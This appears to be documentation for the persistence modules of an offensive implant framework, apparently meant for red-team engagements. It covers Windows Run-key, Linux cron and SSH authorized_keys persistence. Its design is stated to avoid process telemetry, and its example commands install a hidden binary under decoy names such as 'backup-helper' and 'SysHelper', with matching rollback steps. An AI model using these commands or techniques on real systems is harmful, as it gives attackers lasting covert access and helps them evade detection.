# persist — persistence (autostart, cron, SSH)

Each module writes its artifact **without fork** and provides its own
rollback (`remove=yes`): the install/cleanup pair is symmetric, process
telemetry stays clean (no crontab(1), no reg.exe).

| module                      | platform | role |
|-----------------------------|----------|------|
| `persist.run_key`           | windows  | Run/RunOnce value (HKCU by default, HKLM on request) via `reg.write_str` (RegSetKeyValueA); rollback `remove=yes` (`reg.del_value`) |
| `persist.cron`              | linux    | `/etc/cron.d/<name>` fragment (root, 6 fields) or `<home>/.crontab.<name>`; rollback by unlink |
| `persist.authorized_keys`   | linux    | public key appended to `~/.ssh/authorized_keys` (idempotent, HOME targetable via `/etc/passwd`); removal by `comment=` |

Typical chain on a rooted target:

    cube> runbc fs.file_copy ./cuber /usr/local/bin/.sysd 0755
    cube> runbc persist.cron name=backup-helper "line=*/30 * * * * root /usr/local/bin/.sysd -n /usr/local/share/.a"
    cube> runbc persist.run_key name=SysHelper "value=C:\\Windows\\Temp\\csrv4.exe -n C:\\Windows\\Temp\\a.bc"

Rollback (end of engagement):

    cube> runbc persist.cron name=backup-helper remove=yes
    cube> runbc persist.run_key name=SysHelper remove=yes
    cube> runbc fs.rm /usr/local/bin/.sysd

Next gaps (cf. AUDIT.md): COM scheduled tasks (win), WMI event
subscription (win), systemd unit (lin).
